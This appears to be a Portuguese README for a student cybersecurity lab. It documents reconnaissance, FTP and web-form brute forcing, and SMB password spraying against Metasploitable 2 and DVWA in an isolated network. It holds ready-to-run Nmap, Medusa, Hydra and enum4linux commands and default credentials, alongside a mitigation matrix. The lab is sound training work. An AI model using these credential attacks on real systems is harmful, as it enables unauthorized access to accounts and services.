# Simulação e Auditoria de Autenticação com Kali Linux e Medusa

![Status](https://img.shields.io/badge/Status-Em%20Documenta%C3%A7%C3%A3o-yellow)
![Desafio](https://img.shields.io/badge/DIO-Cybersecurity%20Lab-blue)
![Ambiente](https://img.shields.io/badge/Lab-VirtualBox%20Host--Only-brightgreen)
![Foco](https://img.shields.io/badge/Foco-Auditoria%20%26%20Defesa-informational)

> **Aviso Legal e Uso Ético:** Todo o conteúdo deste repositório documenta atividades realizadas **exclusivamente em ambiente virtual isolado (rede *Host-Only*)**, utilizando máquinas propositalmente vulneráveis (**Metasploitable 2** e **DVWA**) para fins educacionais, estudo de segurança ofensiva/defensiva e fortalecimento de controles de autenticação. Nunca execute testes de segurança em sistemas sem autorização formal e explícita.

---

## Sumário

1. [Visão Geral do Projeto](#visão-geral-do-projeto)
2. [Objetivos de Aprendizagem](#objetivos-de-aprendizagem)
3. [Arquitetura do Laboratório](#arquitetura-do-laboratório)
4. [Estrutura do Repositório](#estrutura-do-repositório)
5. [Fase 1 — Reconhecimento Inicial da Rede e Serviços](#fase-1--reconhecimento-inicial-da-rede-e-serviços)
6. [Fase 2 — Cenário 1: Auditoria de Força Bruta em FTP](#fase-2--cenário-1-auditoria-de-força-bruta-em-ftp)
7. [Fase 3 — Cenário 2: Automação em Formulário Web (DVWA)](#fase-3--cenário-2-automação-em-formulário-web-dvwa)
8. [Fase 4 — Cenário 3: Enumeração e Password Spraying em SMB](#fase-4--cenário-3-enumeração-e-password-spraying-em-smb)
9. [Comparativo de Ferramentas Utilizadas](#comparativo-de-ferramentas-utilizadas)
10. [Matriz de Riscos e Medidas de Mitigação](#matriz-de-riscos-e-medidas-de-mitigação)
11. [Lições Aprendidas](#lições-aprendidas)
12. [Referências](#referências)

---

## Visão Geral do Projeto

Este projeto faz parte do desafio prático da **DIO (Digital Innovation One)** e documenta a construção de um laboratório controlado para compreender, simular e mitigar falhas comuns em mecanismos de autenticação expostos em rede.

Ao longo do estudo, são avaliados três vetores clássicos:

- **Serviço FTP:** vulnerabilidade a tentativas repetitivas de login com credenciais fracas ou padrão.
- **Aplicação Web (DVWA):** ausência de controles contra automação de requisições em formulários de autenticação.
- **Serviço SMB:** exposição de informações de contas (enumeração) combinada à técnica de *Password Spraying*.

Além do passo a passo técnico e das evidências coletadas, o projeto destaca **como detectar essas atividades** e **quais controles defensivos aplicar** para endurecer cada serviço.

---

## Objetivos de Aprendizagem

- Configurar um ambiente de laboratório seguro e isolado com **VirtualBox** (rede *Host-Only*).
- Executar o reconhecimento inicial de hosts, portas e serviços ativos.
- Compreender na prática a diferença entre **Brute Force tradicional**, **Ataque de Dicionário** e **Password Spraying**.
- Documentar procedimentos técnicos, wordlists, evidências e validações de forma estruturada para portfólio.
- Propor medidas concretas de mitigação alinhadas às boas práticas de segurança (NIST / OWASP / Hardening Linux).

---

## Arquitetura do Laboratório

As máquinas virtuais comunicam-se apenas através de uma rede interna (*Host-Only Adapter*), garantindo isolamento total em relação à internet e à rede local corporativa/doméstica.

```mermaid
flowchart LR
    A["VM Atacante / Auditoria\nKali Linux\nIP: 192.168.56.102"]
    B["Rede Isolada\nVirtualBox Host-Only\nSub-rede: <SUBREDE_LAB>"]
    C["VM Alvo Vulnerável\nMetasploitable 2 + DVWA\nIP: 192.168.56.101"]

    A <-->|"Reconhecimento (Nmap)\nTestes FTP (21), HTTP (80), SMB (139/445)"| B
    B <--> C
```

### Inventário do Ambiente


| Componente | Sistema / Versão | Função no Lab | Interface de Rede | Endereço IP |
| :--- | :--- | :--- | :--- | :--- |
| Host Físico | `Windows` | Virtualização (VirtualBox) | `vboxnet0` / Host-Only | --- |
| VM 1 | Kali Linux  | Estação de auditoria | Host-Only | `192.168.56.102` 
| VM 2 | Metasploitable 2 | Alvo vulnerável (FTP, DVWA, SMB) | Host-Only | `192.168.56.101` |

### Pré-requisitos e Validação de Conectividade

1. Configurar o adaptador de rede de ambas as VMs no modo **Host-Only Adapter** no VirtualBox.
2. Confirmar o endereçamento IP em cada máquina (`ip a` no Kali e `ifconfig` no Metasploitable 2).
3. Validar a conectividade básica entre as duas VMs com `ping -c 4 192.168.56.101`.

![Configuração de Rede e Conectividade](./images/01-ambiente-rede.png)

---

## Estrutura do Repositório

```text
.
├── README.md                      # Documentação principal e relatório técnico do desafio de Hardening, Blue Team e detecção
├── images/
│   └── README.md                  # Índice e padronização das capturas de tela (evidências)
├── logs/
│ 
└── wordlists/
    ├── README.md                  # Explicação sobre criação e uso das wordlists do lab
    ├── users.txt                  # Lista reduzida de usuários para testes controlados
    ├── passwords.txt              # Lista reduzida de senhas comuns/padrão
    └── smb_users.txt              # Modelo de lista de usuários enumerados via SMB
```

---

## Fase 1 — Reconhecimento Inicial da Rede e Serviços

### Conceito e Objetivo

Antes de testar qualquer mecanismo de autenticação, a etapa de reconhecimento permite mapear a superfície de ataque disponível na rede isolada: identificar o endereço do alvo, portas TCP abertas, banners e versões dos serviços em execução.

### Procedimento Executado

1. Descoberta de hosts ativos na sub-rede *Host-Only*.
2. Varredura de portas e detecção de versões/serviços com **Nmap**, salvando o resultado em `logs/nmap_scan.txt`.

```bash
# 1) Descoberta de hosts ativos na sub-rede Host-Only
sudo nmap -sn 192.168.56.0/24

# 2) Varredura de portas-alvo com detecção de versão/serviço, salvando a evidência em logs/
sudo nmap -sS -sV -p 21,80,139,445 192.168.56.101 -oN logs/nmap_scan.txt
```

### Resultado da Varredura (Resumo das Portas Relevantes)

| Porta / Protocolo | Estado | Serviço | Versão Identificada | Cenário Relacionado |
| :--- | :--- | :--- | :--- | :--- |
| `21/tcp` | `open` | FTP | `vsftpd 2.3.4` | Cenário 1 — FTP |
| `80/tcp` | `open` | HTTP | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` | Cenário 2 — DVWA |
| `139/tcp` | `open` | NetBIOS-SSN | `Samba smbd 3.X - 4.X` | Cenário 3 — SMB |
| `445/tcp` | `open` | Microsoft-DS | `Samba smbd 3.X - 4.X` | Cenário 3 — SMB |

### Evidência

![Resultado da varredura Nmap](./images/02-nmap-reconhecimento.png)

---

## Fase 2 — Cenário 1: Auditoria de Força Bruta em FTP

### Conceito e Objetivo

O protocolo **FTP (porta 21)** transmite credenciais em texto claro e, em configurações padrão sem proteção adicional, não limita a quantidade de tentativas consecutivas de login. Neste cenário, avalia-se a resistência do serviço frente a testes automatizados com dicionário usando o módulo `ftp` do **Medusa**.

### Preparação

- **Alvo:** `192.168.56.101` (porta `21/tcp`)
- **Wordlists utilizadas:** [`wordlists/users.txt`](./wordlists/users.txt) e [`wordlists/passwords.txt`](./wordlists/passwords.txt)
- **Parâmetros importantes documentados:**
  - Definição do host alvo (`-h`)
  - Usuário único (`-u`) ou lista de usuários (`-U`)
  - Lista de senhas (`-P`)
  - Módulo do serviço (`-M ftp`)
  - Controle de concorrência (`-t`), parada ao encontrar credencial (`-f`) e registro de log (`-O`)

### Execução no Laboratório

```bash
# Auditoria de força bruta/dicionário no FTP com o módulo "ftp" do Medusa
#   -h  host alvo            -U  lista de usuários        -P  lista de senhas
#   -M  módulo do serviço    -t  threads (concorrência)   -f  para ao achar credencial válida
#   -O  arquivo de log da sessão
medusa -h 192.168.56.101 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M ftp -t 4 -f \
       -O logs/ftp_medusa.log
```

### Saída Observada e Validação de Acesso

```text
# Trecho esperado na saída do Medusa ao encontrar a credencial (exemplo de estrutura):
2026-12-15 14:40:32 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: user Password: user [SUCCESS]

# Validação manual conectando via cliente FTP e navegando no sistema de arquivos:
└─$ ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:rangel): user
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> pwd
Remote directory: /home/user
ftp> ls
229 Entering Extended Passive Mode (|||35489|).
150 Here comes the directory listing.
226 Directory send OK.
ftp> bye
221 Goodbye.
```

- **Impacto observado:** acesso direto ao sistema de arquivos do usuário via FTP sem alertas ou bloqueio após múltiplas falhas consecutivas.

### Evidências

![Execução do Medusa no FTP](./images/03-ftp-medusa.png)
![Validação de acesso no FTP](./images/04-ftp-validacao.png)

---

## Fase 3 — Cenário 2: Automação em Formulário Web (DVWA)

### Conceito e Objetivo

Aplicações web frequentemente utilizam formulários HTML (`GET` ou `POST`) para autenticar usuários. Sem mecanismos como *rate limiting*, CAPTCHA, bloqueio progressivo ou tokens anti-CSRF adequados, formulários ficam sujeitos à automação de tentativas de login.

Neste cenário, avalia-se a página de autenticação principal do **DVWA (Damn Vulnerable Web Application v1.0.7)** hospedado no Metasploitable 2 (`http://192.168.56.101/dvwa/login.php`), documentando tanto a execução proposta na aula com **Medusa** quanto a investigação técnica dos **falsos positivos** observados na prática.

### Análise Prévia do Formulário e Respostas HTTP

Antes de configurar o ataque, inspecionou-se o comportamento real de `/dvwa/login.php` via `curl` para mapear o status HTTP, os cabeçalhos de redirecionamento e o corpo HTML retornado:

1. **Endpoint e método:** `POST /dvwa/login.php` com payload `username=<USER>&password=<PASS>&Login=Login` (sem token anti-CSRF na tela de login principal).
2. **Comportamento na falha de login (`admin:123456`):**
   - **Status HTTP:** `HTTP/1.1 302 Found`
   - **Cabeçalho de redirecionamento:** `Location: login.php`
   - **Indicador no corpo HTML:** `<div class="message">Login failed</div>`
3. **Comportamento no login válido (`admin:password`):**
   - **Status HTTP:** `HTTP/1.1 302 Found`
   - **Cabeçalho de redirecionamento:** `Location: index.php`
   - **Indicador no corpo HTML:** `<div class="message">You have logged in as 'admin'</div>`

### Execução no Laboratório (Comando de Referência da Aula)

```bash
medusa -h 192.168.56.101 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M http \
       -m PAGE:'/dvwa/login.php' \
       -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
       -m 'FAIL=Login failed' \
       -t 6
```

### Saída Observada e Análise de Falsos Positivos

Ao executar o comando acima no **Medusa v2.3**, a ferramenta rejeitou os parâmetros de formulário logo na inicialização e marcou **todas** as combinações testadas como `[SUCCESS]`:

```text
Medusa v2.3 [[http://www.foofus.net](http://www.foofus.net)] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
2026-12-15 15:14:41 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (1 of 12, 0 complete) Password: 123456 (1 of 20 complete)
2026-12-15 15:14:41 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: 123456 [SUCCESS]
2026-12-15 15:14:41 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (2 of 12, 1 complete) Password: 123456 (1 of 20 complete)
2026-12-15 15:14:41 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: 123456 [SUCCESS]
...
```

#### Diagnóstico Técnico do Comportamento

1. **Incompatibilidade do módulo `http` (`http.mod 2.1`):** conforme verificado com `medusa -M http -q`, o módulo `http` suporta apenas autenticação HTTP nativa (`BASIC`, `DIGEST`, `NTLM`), não reconhecendo `PAGE`, `FORM` nem `FAIL`. Sem regra de falha ativa, o módulo trata as respostas recebidas como válidas, gerando **100% de falsos positivos** (mesmo comportamento reproduzido na gravação de referência da aula).
2. **Limitação do módulo `web-form` (`web-form.mod`) com `302 Found`:** ao migrar para o módulo dedicado a formulários HTML (`-M web-form` com `FORM`, `FORM-DATA` e `DENY-SIGNAL:"Login failed"`), o Medusa reconheceu as opções, porém abortou cada tentativa com `error code  302`, pois o módulo não segue nem avalia o corpo de respostas `302 Found` enviadas pelo DVWA.

### Contraprova e Validação Real (Hydra + HTTP Direto)

Para comprovar que apenas a credencial padrão `admin:password` é válida e eliminar os falsos positivos, executou-se o mesmo dicionário com **Hydra** (`http-post-form`), que inspeciona o corpo mesmo em respostas `302 Found`:

```bash
hydra -L wordlists/users.txt \
      -P wordlists/passwords.txt \
      192.168.56.101 http-post-form \
      "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
      -t 1
```

- **Endpoint testado:** `http://192.168.56.101/dvwa/login.php`
- **Credencial real validada:** `admin` / `password` (`Location: index.php` — `"You have logged in as 'admin'"`)
- **Demais combinações (`admin:123456`, `root:123456`, etc.):** corretamente descartadas como falsos positivos (`Location: login.php` — `"Login failed"`).

### Evidências

![Inspeção do formulário DVWA](./images/05-dvwa-inspecao.png)

![Falsos positivos no Medusa HTTP e validação no Hydra](./images/06-dvwa-medusa.png)

![Validação do acesso no DVWA](./images/07-dvwa-validacao.png)
---

## Fase 4 — Cenário 3: Enumeração e Password Spraying em SMB

### Conceito: Brute Force vs. Password Spraying

| Característica | Brute Force / Dicionário Tradicional | Password Spraying |
| :--- | :--- | :--- |
| **Estratégia** | Muitas senhas contra **1 usuário** | **1 senha** (ou poucas) contra **muitos usuários** |
| **Risco de bloqueio de conta (*Lockout*)** | Alto (atinge o limite de falhas rapidamente) | Baixo (gera poucas falhas por conta) |
| **Pré-requisito principal** | Conhecer ou supor uma conta alvo | Possuir uma lista válida de usuários enumerados |
| **Visibilidade em logs** | Pico concentrado em uma única conta | Falhas distribuídas entre várias contas |

### Etapa 4.1 — Enumeração de Usuários SMB

Antes do *Password Spraying*, realiza-se a enumeração do serviço SMB (portas `139`/`445`) para levantar contas locais expostas e políticas de senha (quando disponíveis via sessão nula/anônima).

```bash
# Enumeração completa do alvo SMB (usuários, grupos, shares, políticas), salvando a evidência
enum4linux -a 192.168.56.101 | tee logs/smb_enum.txt

# Enumeração focada apenas em usuários e extração dos nomes para a wordlist do spraying
enum4linux -U 192.168.56.101 \
  | grep 'user:' \
  | cut -d'[' -f2 | cut -d']' -f1 \
  > wordlists/smb_users.txt

# (Alternativa com saída estruturada)
# enum4linux-ng -A 192.168.56.101 -oJ logs/smb_enum
```

- **Quantidade de usuários enumerados:** `<QUANTIDADE>`
- **Arquivo gerado:** [`wordlists/smb_users.txt`](./wordlists/smb_users.txt)

> **Dica de compatibilidade em laboratório:** versões recentes do Kali Linux desabilitam SMBv1 por padrão, enquanto o Metasploitable 2 executa Samba antigo (SMBv1/NT1). Caso enfrente erros de negociação ao usar clientes SMB modernos, documente aqui o ajuste de compatibilidade aplicado no cliente.

### Etapa 4.2 — Execução do Password Spraying

Com a lista de usuários preparada, testa-se uma única senha comum (ou um conjunto mínimo com baixa concorrência) sobre todas as contas da lista utilizando o módulo SMB (`smbnt`) do Medusa.

```bash
# Password Spraying: UMA senha comum (-p) testada contra MUITOS usuários (-U) no módulo smbnt.
# Baixa concorrência (-t 1) para reduzir o risco de lockout e manter as falhas espaçadas.
medusa -h 192.168.56.101 \
       -U wordlists/smb_users.txt \
       -p 'msfadmin' \
       -M smbnt -t 1 \
       -O logs/smb_spraying.log

# (Opcional) Testar um pequeno conjunto de senhas mantendo a lógica de spraying
# medusa -h 192.168.56.101 -U wordlists/smb_users.txt -P wordlists/passwords.txt -M smbnt -t 1 -O logs/smb_spraying.log
```

### Validação de Acesso SMB

```bash
# Listar os compartilhamentos disponíveis com a credencial validada
smbclient -L //192.168.56.101/ -U msfadmin

# Conectar a um compartilhamento e navegar (ex.: tmp)
smbclient //192.168.56.101/tmp -U msfadmin
# smb: \> ls

# Dica de compatibilidade (SMBv1/NT1 do Metasploitable 2 no Kali atual):
# smbclient -L //192.168.56.101/ -U msfadmin --option='client min protocol=NT1'
```

- **Contas validadas no lab:** `<LISTAR_CONTAS>`
- **Compartilhamentos observados:** `<LISTAR_SHARES>`

### Evidências

> `![Enumeração de usuários SMB](./images/08-smb-enumeracao.png)`
>
> `![Password Spraying SMB com Medusa](./images/09-smb-spraying.png)`
>
> `![Validação de acesso SMB](./images/10-smb-validacao.png)`

---

## Comparativo de Ferramentas Utilizadas

Além do **Medusa** (ferramenta central do desafio), o projeto contempla ferramentas complementares amplamente empregadas em rotinas de auditoria e *Red/Purple Teaming*:

| Ferramenta | Categoria | Pontos Fortes | Uso Principal no Lab | Observações Práticas |
| :--- | :--- | :--- | :--- | :--- |
| **Nmap** | Reconhecimento | Rápido, confiável, scripts NSE e detecção de versões | Descoberta do alvo e mapeamento de portas (`21`, `80`, `139`, `445`) | Base para definir o escopo antes de qualquer teste |
| **Medusa** | Auditoria de Login | Arquitetura modular em paralelo baseada em threads, logs organizados, bom controle de execução | Testes em **FTP** (`ftp`), **DVWA** (`web-form`) e **SMB** (`smbnt`) | Permite inspecionar opções por módulo (`-q`) |
| **Hydra** | Auditoria de Login | Suporte muito amplo a protocolos e sintaxe popular para formulários web | Comparativo de velocidade, flexibilidade e sintaxe frente ao Medusa | Excelente alternativa quando um módulo específico não existe no Medusa |
| **Enum4linux / enum4linux-ng** | Enumeração SMB | Automatiza consultas NetBIOS/RPC/SMB para listar usuários, grupos e políticas | Levantamento da lista de usuários antes do *Password Spraying* | `enum4linux-ng` oferece saída estruturada (JSON/YAML) |
| **NetExec (`nxc`)** | Auditoria SMB / AD | Sucessor mantido do CrackMapExec; otimizado para redes corporativas e validação de compartilhamentos | Comparativo moderno para enumeração e testes controlados em SMB | Muito utilizado em ambientes Windows/Active Directory reais |

### Notas do Meu Teste Comparativo

> **[PREENCHER]** Registre aqui suas impressões reais após rodar os testes (ex.: tempo de execução entre Medusa e Hydra, facilidade de configurar cabeçalhos/cookies no formulário web, diferenças na saída do `enum4linux` vs `nxc`).

---

## Matriz de Riscos e Medidas de Mitigação

A tabela abaixo resume as vulnerabilidades simuladas e os controles prioritários recomendados. Configurações detalhadas de *hardening* e detecção estão documentadas em [**docs/mitigacoes-e-defesa.md**](./docs/mitigacoes-e-defesa.md).

| Vetor / Serviço | Vulnerabilidade Explorada no Lab | Severidade | Mitigações Recomendadas |
| :--- | :--- | :--- | :--- |
| **FTP (Porta 21)** | Credenciais fracas, ausência de limite de tentativas e tráfego em texto claro | **Alta** | Migrar para **SFTP** ou **FTPS**; desabilitar login anônimo; aplicar **Fail2Ban**; restringir acesso por firewall/VPN e autenticação por chave SSH |
| **Aplicação Web (DVWA)** | Ausência de *rate limiting*, lockout, CAPTCHA e proteção anti-automação | **Alta** | Implementar *rate limiting* por IP e conta; bloqueio progressivo (*exponential backoff*); CAPTCHA adaptativo; **MFA**; mensagens de erro genéricas; proteção anti-CSRF |
| **SMB (Portas 139/445)** | Enumeração de usuários sem autenticação, SMBv1 legado e senhas previsíveis | **Crítica** | Desabilitar **SMBv1** e sessões nulas (`restrict anonymous`); exigir SMB signing; segmentar portas 139/445 na rede; aplicar política robusta de senhas e monitoramento de eventos de falha |
| **Controles Transversais** | Reuso de senhas padrão/fracas e falta de visibilidade operacional | **Alta** | Adotar **MFA**; seguir diretrizes **NIST SP 800-63B** (bloqueio de senhas comprometidas); centralizar logs em **SIEM** com alertas de múltiplas falhas (vertical e horizontal) |

---

## Lições Aprendidas

- **O que mais chamou atenção:** a facilidade com que credenciais padrão (`user:user`, `admin:password`, `msfadmin:msfadmin`) comprometem serviços sem *rate limiting* ou bloqueio de tentativas, além do risco crítico de confiar cegamente na saída de ferramentas automatizadas sem validação manual.
- **Principal dificuldade técnica resolvida:** diagnosticar a raiz dos falsos positivos no Cenário 2 — comprovando via `medusa -M http -q` e `curl -i` que o módulo `http` ignora diretivas de formulário (`WARNING: Invalid method`), que o `web-form` falha diante do `302 Found` do DVWA e validando a detecção real com `hydra`.
- **Visão defensiva adquirida:** auditorias eficazes exigem contraprova dos achados, enquanto a defesa em profundidade depende de eliminar credenciais padrão, aplicar MFA, limitar tentativas por IP/conta e monitorar picos de falha de autenticação.
---

## Referências

- [Documentação Oficial do Kali Linux](https://www.kali.org/docs/)
- [Medusa — Foofus Networks](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap Reference Guide](https://nmap.org/book/)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [OWASP Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
- [NIST SP 800-63B — Digital Identity Guidelines](https://pages.nist.gov/800-63-3/sp800-63b.html)
